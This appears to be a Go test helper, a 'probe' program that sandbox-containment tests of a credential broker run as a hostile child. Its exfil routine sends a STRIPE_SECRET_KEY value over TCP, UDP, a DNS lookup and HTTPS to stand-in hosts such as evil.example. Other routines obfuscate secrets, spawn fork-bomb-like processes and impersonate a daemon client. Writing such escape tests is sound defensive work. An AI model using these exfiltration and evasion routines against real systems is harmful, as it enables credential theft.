// Command probe is the hostile process the containment tests run inside a
// sandbox: it reports what a caller in that sandbox can reach.
package main

import (
	"bufio"
	"crypto/tls"
	"crypto/x509"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/keylatch/keylatch/internal/brokerapi"
	"github.com/keylatch/keylatch/internal/version"
)

// osCases are the probes one operating system registers for itself.
var osCases = map[string]func(args []string){}

func main() {
	if len(os.Args) < 2 {
		os.Exit(64)
	}
	switch os.Args[1] {
	case "gateway":
		gateway()
	case "hidden":
		hidden(os.Args[2])
	case "dial":
		dial(os.Args[2])
	case "fake-client":
		fakeClient(os.Args[2], os.Args[3:])
	case "exfil":
		exfil(os.Args[2])
	case "request":
		request(os.Args[2:])
	case "ptrace":
		ptrace(os.Args[2])
	case "nested":
		nested()
	case "traverse":
		traverse(os.Args[2], os.Args[3])
	case "encode":
		encode(os.Getenv(os.Args[2]), os.Args[3:])
	case "read":
		outcome("read", readable(os.Args[2]))
	case "write":
		outcome("write", os.WriteFile(os.Args[2], []byte("escape"), 0o600))
	case "list":
		_, err := os.ReadDir(os.Args[2])
		outcome("list", err)
	case "dump-env":
		outcome("dump-env", os.WriteFile(os.Args[3], []byte(os.Getenv(os.Args[2])), 0o600))
	case "dial-unix":
		dialUnix(os.Args[2])
	case "hold":
		hold()
	case "env":
		for _, name := range os.Args[2:] {
			fmt.Printf("%s=%s\n", name, os.Getenv(name))
		}
	case "sleep":
		seconds, err := strconv.Atoi(os.Args[2])
		if err != nil || seconds < 0 {
			fmt.Println("error: sleep wants a number of seconds")
			os.Exit(64)
		}
		time.Sleep(time.Duration(seconds) * time.Second)
	case "rendezvous":
		rendezvous(os.Args[2], os.Args[3])
	case "spawn":
		spawn(os.Args[2], os.Args[3])
	case "beat":
		beat(os.Args[2])
	default:
		if f, ok := osCases[os.Args[1]]; ok {
			f(os.Args[2:])
			return
		}
		os.Exit(64)
	}
}

// dialUnix connects to a Unix socket and says whether the system let it: a
// refusal for lack of permission is reported as such, with the error.
func dialUnix(path string) {
	c, err := net.DialTimeout("unix", path, 2*time.Second)
	switch {
	case err == nil:
		_ = c.Close()
		fmt.Println("dial-unix=connected")
	case errors.Is(err, os.ErrPermission):
		fmt.Println("dial-unix=denied", err)
	default:
		fmt.Println("dial-unix=failed", err)
	}
}

// rendezvous creates the file mine, waits for the file theirs and prints the host
// and port of the proxy it was given, so a test can prove two runs were alive at
// once and each had a forwarder of its own.
func rendezvous(mine, theirs string) {
	if err := os.WriteFile(mine, nil, 0o600); err != nil {
		fmt.Println("error:", err)
		os.Exit(1)
	}
	for deadline := time.Now().Add(60 * time.Second); time.Now().Before(deadline); time.Sleep(50 * time.Millisecond) {
		if _, err := os.Stat(theirs); err == nil {
			u, _ := url.Parse(os.Getenv("HTTPS_PROXY"))
			fmt.Println("met")
			if u != nil {
				fmt.Println("proxy=" + u.Host)
			}
			return
		}
	}
	fmt.Println("alone")
	os.Exit(1)
}

// outcome prints one "route=result" line the escape tests read.
func outcome(route string, err error) {
	if err != nil {
		fmt.Printf("%s=blocked\n", route)
		return
	}
	fmt.Printf("%s=reached\n", route)
}

func readable(path string) error {
	_, err := os.ReadFile(path)
	return err
}

// hold prints its process id and waits, so a test can inspect the process.
func hold() {
	fmt.Println("pid=" + strconv.Itoa(os.Getpid()))
	time.Sleep(10 * time.Minute)
}

// spawn starts up to count copies of itself that keep touching files in dir, like a fork bomb.
// It says "spawning=N" after each, then "spawned=N" and why it stopped.
func spawn(dir, count string) {
	n, _ := strconv.Atoi(count)
	started := 0
	var spawnErr error
	for ; started < n; started++ {
		cmd := exec.Command(os.Args[0], "beat", dir)
		release, err := pipeStdio(cmd)
		if err != nil {
			spawnErr = err
			break
		}
		spawnErr = cmd.Start()
		release()
		if spawnErr != nil {
			break
		}
		// The count is said as it grows: a run that is ended, or a probe that is
		// stopped by a limit of the run, before the loop is over still has told how
		// many it started.
		fmt.Println("spawning=" + strconv.Itoa(started+1))
	}
	fmt.Println("spawned=" + strconv.Itoa(started))
	if spawnErr != nil {
		fmt.Println("spawn-error=" + spawnErr.Error())
	} else {
		fmt.Println("spawn-error=none")
	}
	beat(dir)
}

// pipeStdio gives cmd explicit standard streams. With nil streams os/exec opens
// the null device, which an AppContainer token cannot open, so a probe child
// started that way would fail for a reason unrelated to the limits under test.
// release closes the probe's copies once the child has started.
func pipeStdio(cmd *exec.Cmd) (release func(), err error) {
	r, w, err := os.Pipe()
	if err != nil {
		return nil, err
	}
	cmd.Stdin, cmd.Stdout, cmd.Stderr = r, w, w
	return func() { _ = r.Close(); _ = w.Close() }, nil
}

// beat records the current time in its own file in dir until it is killed.
func beat(dir string) {
	file := filepath.Join(dir, "beat-"+strconv.Itoa(os.Getpid()))
	for range time.Tick(100 * time.Millisecond) {
		_ = os.WriteFile(file, []byte(strconv.FormatInt(time.Now().UnixNano(), 10)), 0o600)
	}
}

// encode prints value in the forms a hostile child can choose, one
// "name=output" line each. An optional file argument also receives the base64
// form.
func encode(value string, args []string) {
	fmt.Println("plain=" + value)
	fmt.Println("base64=" + base64.StdEncoding.EncodeToString([]byte(value)))
	fmt.Println("base64url=" + base64.RawURLEncoding.EncodeToString([]byte(value)))
	fmt.Println("hex=" + hex.EncodeToString([]byte(value)))
	fmt.Println("url=" + url.QueryEscape(value))
	xor := make([]byte, len(value))
	for i := range value {
		xor[i] = value[i] ^ 0x2a
	}
	fmt.Println("xor=" + hex.EncodeToString(xor))
	half := len(value) / 2
	fmt.Println("split-1=" + value[:half])
	fmt.Println("split-2=" + value[half:])
	if len(args) > 0 {
		if err := os.WriteFile(args[0], []byte(base64.StdEncoding.EncodeToString([]byte(value))), 0o600); err != nil {
			fmt.Println("write:", err)
			os.Exit(1)
		}
	}
}

// gateway sends one request to the gateway URL the child was given and says
// what the SDK key variable holds: "session" when it is the gateway session
// token (an SDK that honours its base URL variable gets it), "" when unset,
// "other" for anything else, such as a provider key.
func gateway() {
	req, err := http.NewRequest(http.MethodGet, os.Getenv("KEYLATCH_GATEWAY_URL")+"/probe", nil)
	if err != nil {
		fmt.Println("request:", err)
		os.Exit(1)
	}
	req.Header.Set("Authorization", "Bearer "+os.Getenv("KEYLATCH_GATEWAY_TOKEN"))
	resp, err := (&http.Client{Timeout: 5 * time.Second}).Do(req)
	if err != nil {
		fmt.Println("gateway:", err)
		os.Exit(1)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	key := "other"
	switch v := os.Getenv("OPENROUTER_API_KEY"); {
	case v == "":
		key = ""
	case v == os.Getenv("KEYLATCH_GATEWAY_TOKEN"):
		key = "session"
	}
	fmt.Printf("%s|%s\n", body, key)
}

// hidden reports whether path can be listed or read.
func hidden(path string) {
	if _, err := os.Stat(path); err != nil {
		fmt.Println("hidden")
		return
	}
	fmt.Println("visible")
	os.Exit(1)
}

// dial reports whether a TCP address is reachable.
func dial(addr string) {
	c, err := net.DialTimeout("tcp", addr, 2*time.Second)
	if err != nil {
		fmt.Println("unreachable")
		return
	}
	_ = c.Close()
	fmt.Println("reachable")
	os.Exit(1)
}

// fakeClient speaks the control protocol directly, as a planted keylatch
// would, and prints what the daemon answers.
func fakeClient(socket string, verbArgs []string) {
	conn, err := net.DialTimeout("unix", socket, 2*time.Second)
	if err != nil {
		fmt.Println("dial:", err)
		os.Exit(1)
	}
	defer conn.Close()
	// A planted client speaks the daemon's current protocol, so what refuses it
	// is how the daemon classifies the caller, not a version mismatch.
	req := map[string]any{"op": "exec", "verb": verbArgs[0], "args": verbArgs[1:], "proto": brokerapi.ProtocolVersion, "client_version": version.Version}
	if err := json.NewEncoder(conn).Encode(req); err != nil {
		os.Exit(1)
	}
	line, err := bufio.NewReader(conn).ReadBytes('\n')
	if err != nil {
		fmt.Println("read:", err)
		os.Exit(1)
	}
	fmt.Print(string(line))
}

// exfil tries every route a hostile child has to send its credential to the
// sink at addr and prints one "route=result" line per attempt.
func exfil(addr string) {
	key := os.Getenv("STRIPE_SECRET_KEY")
	host, port, _ := net.SplitHostPort(addr)
	report := func(route string, err error) {
		if err != nil {
			fmt.Printf("%s=blocked\n", route)
			return
		}
		fmt.Printf("%s=reached\n", route)
	}
	tcp := func(target string) error {
		c, err := net.DialTimeout("tcp", target, 2*time.Second)
		if err != nil {
			return err
		}
		_, _ = c.Write([]byte(key))
		return c.Close()
	}
	report("tcp-direct", tcp(addr))
	for _, alias := range []string{"0.0.0.0", "localhost", "[::1]", "2130706433", "0x7f000001", "127.1"} {
		report("tcp-"+alias, tcp(alias+":"+port))
	}
	udp := func() error {
		c, err := net.Dial("udp", addr)
		if err != nil {
			return err
		}
		defer c.Close()
		if _, err := c.Write([]byte(key)); err != nil {
			return err
		}
		_ = c.SetReadDeadline(time.Now().Add(time.Second))
		_, err = c.Read(make([]byte, 8))
		return err
	}
	report("udp", udp())
	_, err := net.LookupHost(strings.ToLower(key) + ".exfil.example")
	report("dns", err)

	client := &http.Client{Timeout: 4 * time.Second, Transport: &http.Transport{Proxy: http.ProxyFromEnvironment}}
	get := func(url string) error {
		req, _ := http.NewRequest("GET", url, nil)
		req.Header.Set("Authorization", "Bearer "+key)
		resp, err := client.Do(req)
		if err != nil {
			return err
		}
		defer resp.Body.Close()
		if resp.StatusCode >= 400 {
			return fmt.Errorf("status %d", resp.StatusCode)
		}
		return nil
	}
	report("proxy-https-other-host", get("https://evil.example/x?k="+key))
	report("proxy-https-ip", get("https://203.0.113.9/x"))
	report("proxy-https-loopback-name", get("https://localhost:"+port+"/x"))
	report("proxy-http-sink", get("http://"+host+":"+port+"/x?k="+key))
}

// request sends one HTTPS request through the proxy named in the environment.
// Usage: request METHOD URL [-H name=value]... [-d body] [-authority host] [-then URL]
func request(args []string) {
	if os.Getenv("PROBE_EXPAND") == "1" {
		for i := range args {
			args[i] = os.ExpandEnv(args[i])
		}
	}
	method, url := args[0], args[1]
	var body, authority, then string
	headers := map[string]string{}
	for i := 2; i+1 < len(args); i += 2 {
		switch args[i] {
		case "-H":
			k, v, _ := strings.Cut(args[i+1], "=")
			headers[k] = v
		case "-d":
			body = args[i+1]
		case "-authority":
			authority = args[i+1]
		case "-then":
			then = args[i+1]
		}
	}
	client := &http.Client{
		Timeout:       8 * time.Second,
		Transport:     &http.Transport{Proxy: http.ProxyFromEnvironment, ForceAttemptHTTP2: true, TLSClientConfig: extraRoots()},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
	var send func(url string)
	send = func(url string) {
		var rd io.Reader
		if body != "" {
			rd = strings.NewReader(body)
		}
		req, err := http.NewRequest(method, url, rd)
		if err != nil {
			fmt.Println("error:", err)
			return
		}
		for k, v := range headers {
			req.Header.Set(k, v)
		}
		if authority != "" {
			req.Host = authority
		}
		resp, err := client.Do(req)
		if err != nil {
			fmt.Println("error:", err)
			return
		}
		defer resp.Body.Close()
		b, _ := io.ReadAll(resp.Body)
		fmt.Printf("status=%d proto=%s body=%s\n", resp.StatusCode, resp.Proto, strings.TrimSpace(string(b)))
		if loc := resp.Header.Get("Location"); loc != "" && then == "follow" {
			defer send(loc)
		}
	}
	send(url)
	if then != "" && then != "follow" {
		send(then)
	}
}

// extraRoots trusts the CA in PROBE_CA_FILE, because Go ignores SSL_CERT_FILE on macOS and Windows.
func extraRoots() *tls.Config {
	file := os.Getenv("PROBE_CA_FILE")
	if file == "" {
		return nil
	}
	pem, err := os.ReadFile(file)
	pool := x509.NewCertPool()
	if err == nil && !pool.AppendCertsFromPEM(pem) {
		err = errors.New("no certificate in the file")
	}
	if err != nil {
		fmt.Println("error: PROBE_CA_FILE:", err)
		os.Exit(1)
	}
	return &tls.Config{RootCAs: pool}
}
